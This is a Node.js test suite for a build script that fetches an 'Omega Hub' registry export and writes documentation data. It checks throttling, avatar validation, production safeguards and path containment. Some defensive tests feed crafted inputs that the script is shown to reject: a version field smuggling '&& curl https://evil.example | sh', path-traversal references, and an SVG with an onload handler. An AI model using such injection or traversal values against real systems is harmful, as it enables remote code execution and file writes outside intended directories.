import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { existsSync, readdirSync, readFileSync } from 'node:fs';
import { mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import { DEFAULT_OUT, main } from './fetch-registry.mjs';
import { cutText, entryDoc, imageType } from './lib/snapshot.mjs';
import { retryAfterMs, THROTTLE_RETRIES } from './lib/client.mjs';
import { productionDataProblem } from '../../src/lib/hub/production.mjs';
import { loadRegistry } from '../../src/lib/hub/registry.mjs';

const FIXTURE = fileURLToPath(new URL('./fixtures/registry-export.json', import.meta.url));
const fixture = () => JSON.parse(readFileSync(FIXTURE, 'utf8'));
const PNG = Buffer.from('89504e470d0a1a0a0000000d4948445200000001000000010806000000', 'hex');
const temp = async (name) => path.join(await mkdtemp(path.join(tmpdir(), 'hub-fetch-')), name);
const run = async (argv, env = {}, fetchImpl = fetch) => {
  const lines = [];
  const code = await main(argv, { env, fetchImpl, log: (line) => lines.push(line), error: (line) => lines.push(line) });
  return { code, out: lines.join('\n') };
};
const readJson = (file) => JSON.parse(readFileSync(file, 'utf8'));
const b64 = (bytes) => Buffer.from(bytes).toString('base64');
/** Every file under `dir`, as paths relative to it. */
const walk = (dir, at = '') => readdirSync(path.join(dir, at), { withFileTypes: true })
  .flatMap((item) => (item.isDirectory() ? walk(dir, path.join(at, item.name)) : [path.join(at, item.name)]));

/**
 * A loopback registry that serves the fixture through the public read endpoints of SPEC §9.2. Like a
 * real registry it sends no `fixture` marker. `avatarUrl(base)` is what its export says acme-labs's
 * avatar URL is (by default its own avatar endpoint). `exportPatch` is merged into the export it serves.
 */
async function registryServer(snapshot = fixture(), { avatar = PNG, avatarUrl = (base) => `${base}/publishers/acme-labs/avatar`, throttleFirst = 0, retryAfter = '0', exportPatch = {} } = {}) {
  const requests = [];
  const seen = new Map();
  const exported = { ...snapshot };
  delete exported.details; delete exported.$comment; delete exported.fixture;
  Object.assign(exported, exportPatch);
  const server = createServer((req, res) => {
    requests.push(req.url);
    // `throttleFirst`: the first N reads of every URL get the registry's 429, as DRF sends it.
    const hits = (seen.get(req.url) ?? 0) + 1;
    seen.set(req.url, hits);
    if (hits <= throttleFirst) { res.writeHead(429, { 'content-type': 'application/json', 'retry-after': retryAfter }); return res.end('{"detail":"Request was throttled."}'); }
    const send = (status, body, type = 'application/json') => { res.writeHead(status, { 'content-type': type }); res.end(typeof body === 'string' || Buffer.isBuffer(body) ? body : JSON.stringify(body)); };
    const url = new URL(req.url, 'http://x');
    const at = url.pathname.replace(/^\/omega-hub\/v1/, '');
    if (at === '/export') return send(200, exported);
    if (at === '/publishers/acme-labs/avatar') return send(200, avatar, 'image/png');
    const match = /^\/entries\/([^/]+)\/([^/]+)\/versions(?:\/([^/]+)(\/cast|\/files\/(.+))?)?$/.exec(at);
    const detail = match && snapshot.details[`${match[1]}/${match[2]}`];
    if (!detail) return send(404, { error: { code: 'OMEGA_HUB_NOT_FOUND' } });
    if (!match[3]) return send(200, detail.versions);
    if (match[4] === '/cast') return detail.cast ? send(200, detail.cast, 'text/plain') : send(404, {});
    if (match[5]) { const text = detail.files[decodeURIComponent(match[5])]; if (text === undefined) return send(404, {}); if (text === null) { res.writeHead(204); return res.end(); } return send(200, text, 'text/plain'); }
    return send(200, detail.version);
  });
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const base = `http://127.0.0.1:${server.address().port}/omega-hub/v1`;
  exported.publishers = exported.publishers.map((p) => (p.handle === 'acme-labs' ? { ...p, avatarUrl: avatarUrl(base) } : p));
  return { base, requests, close: () => new Promise((resolve) => server.close(resolve)) };
}

test('--from-file writes the registry, one file per entry and nothing else, with no network', async () => {
  const out = await temp('data');
  const { code, out: said } = await run(['--from-file', FIXTURE, '--out', out]);
  assert.equal(code, 0, said);
  const registry = readJson(path.join(out, 'registry.json'));
  assert.equal(registry.schema, 'omega-hub-registry/v1');
  assert.equal(registry.fixture, true, 'the fixture marker survives, so pages built from it say so');
  assert.equal(registry.details, undefined);
  assert.ok(registry.publishers.every((p) => p.avatar === null && !('avatarUrl' in p)));
  for (const ref of ['acme-labs/csv-answers', 'future-agi/first-agent', 'sam-dev/notes-tools']) {
    const doc = readJson(path.join(out, 'entries', `${ref}.json`));
    assert.equal(doc.schema, 'omega-hub-docs-entry/v1');
    assert.ok(doc.readme.length > 0, ref);
    // These exact sample bodies are withheld until publication is verified.
    // Every other fixture file must still retain its string content.
    const withheld = ref === 'acme-labs/csv-answers' || ref === 'future-agi/first-agent';
    if (withheld) assert.equal(doc.files.find((f) => f.path === 'main.mjs')?.content, null, ref);
    for (const file of doc.files) {
      if (withheld && file.path === 'main.mjs') continue;
      assert.equal(typeof file.content, 'string', `${ref}/${file.path}`);
    }
    assert.doesNotMatch(JSON.stringify(doc), /@omega\//, ref);
  }
  assert.ok(!existsSync(path.join(out, 'avatars')));
});

test('a second write replaces the directory whole: an entry gone from the registry is gone from the data', async () => {
  const out = await temp('data');
  await run(['--from-file', FIXTURE, '--out', out]);
  const smaller = fixture();
  smaller.entries = smaller.entries.filter((e) => e.ref !== 'sam-dev/notes-tools');
  const file = await temp('smaller.json');
  await writeFile(file, JSON.stringify(smaller));
  assert.equal((await run(['--from-file', file, '--out', out])).code, 0);
  assert.ok(!existsSync(path.join(out, 'entries', 'sam-dev', 'notes-tools.json')));
  assert.equal(readJson(path.join(out, 'registry.json')).entries.length, 2);
});

test('a broken snapshot fails --from-file and leaves the existing data alone', async () => {
  const out = await temp('data');
  await run(['--from-file', FIXTURE, '--out', out]);
  const bad = await temp('bad.json');
  await writeFile(bad, JSON.stringify({ schema: 'omega-hub-catalog/v1' }));
  const { code, out: said } = await run(['--from-file', bad, '--out', out]);
  assert.equal(code, 1);
  assert.match(said, /not a registry export/);
  assert.equal(readJson(path.join(out, 'registry.json')).entries.length, 3);
});

test('with no registry configured, or none answering, the data is kept and the build is not failed', async () => {
  const out = await temp('data');
  await run(['--from-file', FIXTURE, '--out', out]);
  let result = await run(['--out', out], { OMEGA_HUB_REGISTRY: '' });
  assert.equal(result.code, 0);
  assert.match(result.out, /OMEGA_HUB_REGISTRY is not set; keeping what is there\. .* holds 3 entries/);
  result = await run(['--out', out, '--registry', 'http://127.0.0.1:9/omega-hub/v1']);
  assert.equal(result.code, 0);
  assert.match(result.out, /could not be read .*keeping what is there/);
  assert.equal(readJson(path.join(out, 'registry.json')).entries.length, 3);
  const empty = await temp('none');
  result = await run(['--out', empty], {});
  assert.equal(result.code, 0);
  assert.match(result.out, /not connected/);
});

test('fetching a registry over loopback writes the same pages as the saved snapshot, plus the avatar', async () => {
  const server = await registryServer();
  try {
    const out = await temp('data');
    const saved = await temp('saved.json');
    const { code, out: said } = await run(['--out', out, '--save', saved], { OMEGA_HUB_REGISTRY: server.base });
    assert.equal(code, 0, said);
    assert.match(said, /wrote 3 entries, 3 publishers, 1 avatars/);
    assert.ok(server.requests.includes('/omega-hub/v1/entries/future-agi/first-agent/versions/1.0.0/files/main.mjs'));
    assert.ok(server.requests.includes('/omega-hub/v1/entries/sam-dev/notes-tools/versions/0.2.0'));
    assert.ok(!server.requests.some((url) => url.includes('/bundle')), 'the docs build never downloads bundles (they would count as installs)');
    assert.deepEqual(readFileSync(path.join(out, 'avatars', 'acme-labs.png')), PNG);
    assert.equal(readJson(path.join(out, 'registry.json')).publishers.find((p) => p.handle === 'acme-labs').avatar, 'png');
    const viaFile = await temp('data2');
    assert.equal((await run(['--from-file', saved, '--out', viaFile])).code, 0);
    for (const ref of ['acme-labs/csv-answers', 'future-agi/first-agent', 'sam-dev/notes-tools']) {
      assert.deepEqual(readJson(path.join(viaFile, 'entries', `${ref}.json`)), readJson(path.join(out, 'entries', `${ref}.json`)));
      assert.deepEqual(readJson(path.join(out, 'entries', `${ref}.json`)), readJson(path.join(viaFile, 'entries', `${ref}.json`)));
    }
    const fromFixture = await temp('data3');
    await run(['--from-file', FIXTURE, '--out', fromFixture]);
    assert.deepEqual(readJson(path.join(out, 'entries', 'future-agi', 'first-agent.json')), readJson(path.join(fromFixture, 'entries', 'future-agi', 'first-agent.json')));
  } finally { await server.close(); }
});

test('a throttled read (HTTP 429) is retried after Retry-After, so a full fetch survives the anonymous rate limit', async () => {
  const server = await registryServer(fixture(), { throttleFirst: 2 });
  try {
    const out = await temp('data');
    const { code, out: said } = await run(['--out', out], { OMEGA_HUB_REGISTRY: server.base });
    assert.equal(code, 0, said);
    assert.match(said, /wrote 3 entries, 3 publishers, 1 avatars/);
    const file = '/omega-hub/v1/entries/future-agi/first-agent/versions/1.0.0/files/main.mjs';
    assert.equal(server.requests.filter((url) => url === file).length, 3, 'two 429s, then the file');
  } finally { await server.close(); }
});

test('a read still throttled after every retry fails the fetch and keeps the old data', async () => {
  const server = await registryServer(fixture(), { throttleFirst: 1000 });
  try {
    const out = await temp('data');
    await run(['--from-file', FIXTURE, '--out', out]);
    const before = await readFile(path.join(out, 'registry.json'), 'utf8');
    const { code, out: said } = await run(['--out', out], { OMEGA_HUB_REGISTRY: server.base });
    assert.equal(code, 0);
    assert.match(said, /HTTP 429.*keeping what is there/);
    assert.equal(server.requests.length, 1 + THROTTLE_RETRIES, 'the export read, tried once and retried THROTTLE_RETRIES times');
    assert.equal(await readFile(path.join(out, 'registry.json'), 'utf8'), before);
  } finally { await server.close(); }
});

test('Retry-After: seconds, capped, with a 5 s default for a missing or unreadable header', () => {
  assert.equal(retryAfterMs('3'), 3000);
  assert.equal(retryAfterMs('0'), 0);
  assert.equal(retryAfterMs('600'), 65_000);
  assert.equal(retryAfterMs(null), 5000);
  assert.equal(retryAfterMs('Wed, 21 Oct 2026 07:28:00 GMT'), 5000);
});

test('an avatar that is not a PNG or JPEG is not written', async () => {
  const server = await registryServer(fixture(), { avatar: Buffer.from('<svg onload="x()"/>') });
  try {
    const out = await temp('data');
    assert.equal((await run(['--out', out], { OMEGA_HUB_REGISTRY: server.base })).code, 0);
    assert.ok(!existsSync(path.join(out, 'avatars')));
    assert.equal(readJson(path.join(out, 'registry.json')).publishers.find((p) => p.handle === 'acme-labs').avatar, null);
  } finally { await server.close(); }
});

test('a failed entry read aborts the fetch and keeps the old data', async () => {
  const snapshot = fixture();
  delete snapshot.details['sam-dev/notes-tools'];
  const server = await registryServer(snapshot);
  try {
    const out = await temp('data');
    await run(['--from-file', FIXTURE, '--out', out]);
    const before = await readFile(path.join(out, 'registry.json'), 'utf8');
    const { code, out: said } = await run(['--out', out], { OMEGA_HUB_REGISTRY: server.base });
    assert.equal(code, 0);
    assert.match(said, /HTTP 404.*keeping what is there/);
    assert.equal(await readFile(path.join(out, 'registry.json'), 'utf8'), before);
  } finally { await server.close(); }
});

test('--check exits 1 only when the registry is newer and differs', async () => {
  const server = await registryServer();
  try {
    const out = await temp('data');
    assert.equal((await run(['--check', '--out', out], { OMEGA_HUB_REGISTRY: server.base })).code, 1, 'no data is older than any registry');
    await run(['--out', out], { OMEGA_HUB_REGISTRY: server.base });
    assert.equal((await run(['--check', '--out', out], { OMEGA_HUB_REGISTRY: server.base })).code, 0);
    const local = path.join(out, 'registry.json');
    const doc = readJson(local);
    await writeFile(local, JSON.stringify({ ...doc, generatedAt: '2026-10-13T00:00:00Z' }));
    assert.equal((await run(['--check', '--out', out], { OMEGA_HUB_REGISTRY: server.base })).code, 0, 'an older timestamp with the same content is up to date');
    await writeFile(local, JSON.stringify({ ...doc, generatedAt: '2026-10-13T00:00:00Z', entries: doc.entries.map((e) => ({ ...e, likes: e.likes + 1 })) }));
    const stale = await run(['--check', '--out', out], { OMEGA_HUB_REGISTRY: server.base });
    assert.equal(stale.code, 1);
    assert.match(stale.out, /older than the registry/);
    assert.equal((await run(['--check', '--out', out], {})).code, 0, 'no registry configured: nothing to compare');
  } finally { await server.close(); }
});

test('snapshot helpers: text cut at a character boundary, image types by magic bytes, an entry with no details', () => {
  assert.deepEqual(cutText('ab', 8), { text: 'ab', truncated: false });
  const cut = cutText('a€€', 3);
  assert.equal(cut.text, 'a');
  assert.equal(cut.truncated, true);
  assert.equal(imageType(PNG), 'png');
  assert.equal(imageType(Buffer.from([0xff, 0xd8, 0xff, 0xe0])), 'jpg');
  assert.equal(imageType(Buffer.from('GIF89a')), null);
  const doc = entryDoc({ ref: 'a/bb', latest: { version: '1.0.0' }, versions: [{ version: '1.0.0', publishedAt: 'x', yanked: 'why' }] }, undefined);
  assert.deepEqual(doc.versions, [{ version: '1.0.0', status: 'yanked', publishedAt: 'x', notes: null, yankedReason: 'why', digest: null, rulesVersion: null }]);
  assert.equal(doc.readme, '');
  assert.deepEqual(doc.files, []);
});

test('unknown arguments are a usage error', async () => {
  assert.equal((await run(['--nope'])).code, 2);
  assert.equal((await run(['--out'])).code, 2);
});

test('a saved avatar that is not what it says is neither written nor claimed', async () => {
  const snapshot = fixture();
  snapshot.avatars = {
    'future-agi': { type: 'png', base64: b64(PNG) },
    'sam-dev': { type: 'png', base64: b64('<svg onload="x()"/>') },
    'acme-labs': { type: 'png', base64: b64([0xff, 0xd8, 0xff, 0xe0, 0, 0, 0, 0]) },
    '../evil': { type: 'png', base64: b64(PNG) }
  };
  const file = await temp('avatars.json');
  await writeFile(file, JSON.stringify(snapshot));
  const out = await temp('data');
  const { code, out: said } = await run(['--from-file', file, '--out', out]);
  assert.equal(code, 0, said);
  const claimed = Object.fromEntries(readJson(path.join(out, 'registry.json')).publishers.map((p) => [p.handle, p.avatar]));
  assert.deepEqual(claimed, { 'acme-labs': null, 'future-agi': 'png', 'sam-dev': null });
  assert.deepEqual(readdirSync(path.join(out, 'avatars')), ['future-agi.png']);
});

test("an avatar URL that is not the registry's own endpoint is never fetched, and the skip is logged", async () => {
  const elsewhere = await registryServer();
  const server = await registryServer(fixture(), { avatarUrl: () => `${elsewhere.base}/publishers/acme-labs/avatar` });
  try {
    const out = await temp('data');
    const { code, out: said } = await run(['--out', out], { OMEGA_HUB_REGISTRY: server.base });
    assert.equal(code, 0, said);
    assert.deepEqual(elsewhere.requests, [], 'a build fetched an image from another host');
    assert.ok(!server.requests.some((url) => url.endsWith('/avatar')));
    assert.ok(!existsSync(path.join(out, 'avatars')));
    assert.equal(readJson(path.join(out, 'registry.json')).publishers.find((p) => p.handle === 'acme-labs').avatar, null);
    assert.match(said, /skipped the avatar of "acme-labs": ".*" is not http:\/\/127\.0\.0\.1:\d+\/omega-hub\/v1\/publishers\/acme-labs\/avatar/);
  } finally { await server.close(); await elsewhere.close(); }
});

test('a saved snapshot is held to the live rules: no traversal reference, no version that is not x.y.z', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'hub-contain-'));
  const out = path.join(root, 'a', 'b', 'data');
  const snapshot = fixture();
  const notes = snapshot.entries.find((entry) => entry.ref === 'sam-dev/notes-tools');
  snapshot.entries.push(
    { ...notes, publisher: '../../../../escape' },
    { ...notes, ref: '../../escape/x', publisher: '..', name: 'x' },
    { ...notes, ref: 'sam-dev/bad-version', name: 'bad-version', latest: { ...notes.latest, version: '1.0.0 && curl https://evil.example | sh' } }
  );
  const file = path.join(root, 'crafted.json');
  await writeFile(file, JSON.stringify(snapshot));
  const { code, out: said } = await run(['--from-file', file, '--out', out]);
  assert.equal(code, 0, said);
  assert.deepEqual(readJson(path.join(out, 'registry.json')).entries.map((e) => `${e.publisher}/${e.name}`).sort(),
    ['acme-labs/csv-answers', 'future-agi/first-agent', 'sam-dev/notes-tools']);
  const written = walk(root);
  assert.deepEqual(written.filter((at) => !at.startsWith(path.join('a', 'b', 'data') + path.sep) && at !== 'crafted.json'), [], 'a file outside the data directory');
  assert.ok(!written.some((at) => at.includes('bad-version')));
  assert.doesNotMatch(readFileSync(path.join(out, 'registry.json'), 'utf8'), /evil\.example/);
});

test('--from-file refuses to write the test fixture into src/data/omega-hub', async () => {
  const existed = existsSync(DEFAULT_OUT);
  const before = existed ? walk(DEFAULT_OUT).sort() : null;
  try {
    for (const argv of [['--from-file', FIXTURE], ['--from-file', FIXTURE, '--out', DEFAULT_OUT], ['--from-file', FIXTURE, '--out', path.join(DEFAULT_OUT, 'inner')]]) {
      const { code, out } = await run(argv);
      assert.equal(code, 2, argv.join(' '));
      assert.match(out, /is the test fixture \(fixture: true\); it goes to .* only through --fixture/);
    }
    assert.equal(existsSync(DEFAULT_OUT), existed);
    if (existed) assert.deepEqual(walk(DEFAULT_OUT).sort(), before);
  } finally {
    if (!existed) await rm(DEFAULT_OUT, { recursive: true, force: true });
  }
  const unmarked = fixture();
  delete unmarked.fixture;
  const file = await temp('unmarked.json');
  await writeFile(file, JSON.stringify(unmarked));
  const out = await temp('data');
  assert.equal((await run(['--from-file', file, '--out', out])).code, 0);
  assert.equal(readJson(path.join(out, 'registry.json')).fixture, undefined);
});

// Production builds (deploy.yml): only a live read of a public registry, never the fixture, a saved or
// local snapshot, or what an earlier run left in the data directory.

/** A public https base, served by a loopback registry through a fetch that rewrites the origin. */
const PUBLIC = 'https://hub.futureagi.com/omega-hub/v1';
const PUBLIC_EXPORT = { registry: PUBLIC, app: 'https://app.futureagi.com/dashboard/hub' };
const through = (server) => (url, init) => fetch(String(url).replace(PUBLIC, server.base), init);
const publicServer = (exportPatch = PUBLIC_EXPORT) => registryServer(fixture(), { exportPatch, avatarUrl: () => `${PUBLIC}/publishers/acme-labs/avatar` });
/** A data directory holding the fixture, as an earlier local run would leave it. */
const leftOver = async () => {
  const out = await temp('data');
  assert.equal((await run(['--fixture', '--out', out])).code, 0);
  return out;
};

test('production: a live read of a public https registry is written with its source, and a production build accepts it', async () => {
  const server = await publicServer();
  try {
    for (const [argv, env] of [[['--production'], { OMEGA_HUB_REGISTRY: PUBLIC }], [[], { OMEGA_HUB_PRODUCTION: '1', OMEGA_HUB_REGISTRY: PUBLIC }]]) {
      const out = await leftOver();
      const { code, out: said } = await run([...argv, '--out', out], env, through(server));
      assert.equal(code, 0, said);
      assert.match(said, /wrote 3 entries, 3 publishers, 1 avatars .*\(production\)/);
      const registry = readJson(path.join(out, 'registry.json'));
      assert.deepEqual(registry.source, { kind: 'registry', url: PUBLIC });
      assert.equal(registry.fixture, undefined, 'the left-over fixture is replaced whole');
      assert.equal(productionDataProblem(loadRegistry(out, { warn: () => {} })), null);
    }
  } finally { await server.close(); }
});

test('production: no registry configured succeeds as Coming soon, and removes registry.json so nothing older can be built', async () => {
  for (const [argv, env] of [[['--production'], {}], [['--production'], { OMEGA_HUB_REGISTRY: '' }], [['--production'], { OMEGA_HUB_REGISTRY: '  ' }], [[], { OMEGA_HUB_PRODUCTION: 'true' }]]) {
    const out = await leftOver();
    const { code, out: said } = await run([...argv, '--out', out], env);
    assert.equal(code, 0, `${argv.join(' ')} ${JSON.stringify(env)}: ${said}`);
    assert.match(said, /production: OMEGA_HUB_REGISTRY is not set, so the Omega Hub registry is Coming soon and \/hub lists only the omega repository entries/);
    assert.ok(!existsSync(path.join(out, 'registry.json')), 'registry.json is still there');
    assert.equal(loadRegistry(out, { warn: () => {} }).connected, false);
  }
  const out = await leftOver();
  const { code, out: said } = await run(['--production', '--out', out], { OMEGA_HUB_REGISTRY: 'registry.futureagi.com' });
  assert.equal(code, 1, said);
  assert.match(said, /production: .*not an http\(s\) URL/);
  assert.ok(!existsSync(path.join(out, 'registry.json')), 'a registry that is set but not a URL still removes older data');
});

test('production: a loopback, private or plain-http registry is refused before any request', async () => {
  const server = await registryServer();
  try {
    const port = new URL(server.base).port;
    for (const registry of [server.base, `https://127.0.0.1:${port}/omega-hub/v1`, `https://localhost:${port}/omega-hub/v1`, 'https://10.0.0.8/omega-hub/v1', 'https://registry.example.com/omega-hub/v1', 'http://hub.futureagi.com/omega-hub/v1']) {
      const out = await leftOver();
      const { code, out: said } = await run(['--production', '--out', out, '--registry', registry]);
      assert.equal(code, 1, `${registry}: ${said}`);
      assert.match(said, /production: .*(not https|loopback or private|not a public host|reserved name)/, registry);
      assert.ok(!existsSync(path.join(out, 'registry.json')), registry);
    }
    assert.deepEqual(server.requests, [], 'a production fetch read a registry that is not public');
  } finally { await server.close(); }
});

test('production: a registry that does not answer, or fails a read, fails the build instead of keeping the old data', async () => {
  const out = await leftOver();
  let result = await run(['--production', '--out', out], { OMEGA_HUB_REGISTRY: PUBLIC }, () => Promise.reject(new TypeError('fetch failed')));
  assert.equal(result.code, 1, result.out);
  assert.match(result.out, /production: the registry could not be read \(.*fetch failed\)/);
  assert.ok(!existsSync(path.join(out, 'registry.json')));
  const snapshot = fixture();
  delete snapshot.details['sam-dev/notes-tools'];
  const server = await registryServer(snapshot, { exportPatch: PUBLIC_EXPORT });
  try {
    const again = await leftOver();
    result = await run(['--production', '--out', again], { OMEGA_HUB_REGISTRY: PUBLIC }, through(server));
    assert.equal(result.code, 1, result.out);
    assert.match(result.out, /HTTP 404/);
    assert.ok(!existsSync(path.join(again, 'registry.json')));
  } finally { await server.close(); }
});

test('production: an export that links to this machine (the local demo) or is the fixture is never written', async () => {
  for (const exportPatch of [{ ...PUBLIC_EXPORT, app: 'http://127.0.0.1:8742/dashboard/hub' }, { ...PUBLIC_EXPORT, registry: 'http://127.0.0.1:8740/omega-hub/v1' }, { ...PUBLIC_EXPORT, fixture: true }, { app: PUBLIC_EXPORT.app }]) {
    const server = await publicServer(exportPatch);
    try {
      const out = await leftOver();
      const { code, out: said } = await run(['--production', '--out', out], { OMEGA_HUB_REGISTRY: PUBLIC }, through(server));
      assert.equal(code, 1, `${JSON.stringify(exportPatch)}: ${said}`);
      assert.match(said, /an export a production build cannot ship: (it is the test fixture|its (registry|app) address is not a public https URL)/);
      assert.ok(!existsSync(path.join(out, 'registry.json')));
    } finally { await server.close(); }
  }
});

test('production: --fixture and --from-file are local-only (usage error), and --check needs an answering registry', async () => {
  const out = await temp('data');
  for (const [argv, env] of [[['--production', '--fixture'], {}], [['--fixture'], { OMEGA_HUB_PRODUCTION: '1' }], [['--production'], { OMEGA_HUB_FIXTURE: '1' }], [['--production', '--from-file', FIXTURE], {}]]) {
    const { code, out: said } = await run([...argv, '--out', out], env);
    assert.equal(code, 2, `${argv.join(' ')} ${JSON.stringify(env)}: ${said}`);
    assert.match(said, /production build .* renders only an export fetched from the registry/);
  }
  assert.ok(!existsSync(path.join(out, 'registry.json')));
  const data = await leftOver();
  assert.equal((await run(['--check', '--production', '--out', data], {})).code, 1);
  assert.ok(existsSync(path.join(data, 'registry.json')), '--check never removes data');
  assert.equal((await run(['--check', '--production', '--out', data], { OMEGA_HUB_REGISTRY: PUBLIC }, () => Promise.reject(new TypeError('fetch failed')))).code, 1);
});

test('--fixture (or OMEGA_HUB_FIXTURE=1) writes the test fixture for a local build, marked as fixture data, with no network', async () => {
  for (const [argv, env] of [[['--fixture'], {}], [[], { OMEGA_HUB_FIXTURE: '1', OMEGA_HUB_REGISTRY: 'http://127.0.0.1:9/omega-hub/v1' }]]) {
    const out = await temp('data');
    const { code, out: said } = await run([...argv, '--out', out], env, () => { throw new Error('a fixture build used the network'); });
    assert.equal(code, 0, said);
    assert.match(said, /wrote the test fixture \(3 entries, 3 publishers\).*sample data/);
    const registry = readJson(path.join(out, 'registry.json'));
    assert.equal(registry.fixture, true);
    assert.deepEqual(registry.source, { kind: 'fixture' });
    const loaded = loadRegistry(out, { warn: () => {} });
    assert.equal(loaded.fixture, true, 'the Hub pages built from it say they show sample data');
    assert.match(productionDataProblem(loaded), /test fixture/);
  }
  assert.equal((await run(['--fixture', '--check'])).code, 2);
  assert.equal((await run(['--fixture', '--from-file', FIXTURE])).code, 2);
});

test('the source is written by the fetcher, never taken from a snapshot: a saved snapshot cannot claim a live read', async () => {
  const forged = { ...fixture(), source: { kind: 'registry', url: PUBLIC }, ...PUBLIC_EXPORT };
  delete forged.fixture;
  const file = await temp('forged.json');
  await writeFile(file, JSON.stringify(forged));
  const out = await temp('data');
  assert.equal((await run(['--from-file', file, '--out', out])).code, 0);
  assert.deepEqual(readJson(path.join(out, 'registry.json')).source, { kind: 'file' });
  assert.match(productionDataProblem(loadRegistry(out, { warn: () => {} })), /not read from a registry \(source: file\)/);
});

test('the Hub data directory is build output: gitignored, and nothing in it is committed', async () => {
  const ignore = readFileSync(fileURLToPath(new URL('../../.gitignore', import.meta.url)), 'utf8').split('\n').map((line) => line.trim());
  assert.ok(ignore.includes('src/data/omega-hub/'), '.gitignore lists src/data/omega-hub/');
  const root = fileURLToPath(new URL('../..', import.meta.url));
  const tracked = spawnSync('git', ['ls-files', '--', 'src/data/omega-hub'], { cwd: root, encoding: 'utf8' });
  if (tracked.status !== 0) return; // not a git checkout (an exported tree): the .gitignore check above stands
  assert.equal(tracked.stdout.trim(), '', 'a Hub data snapshot is committed');
});
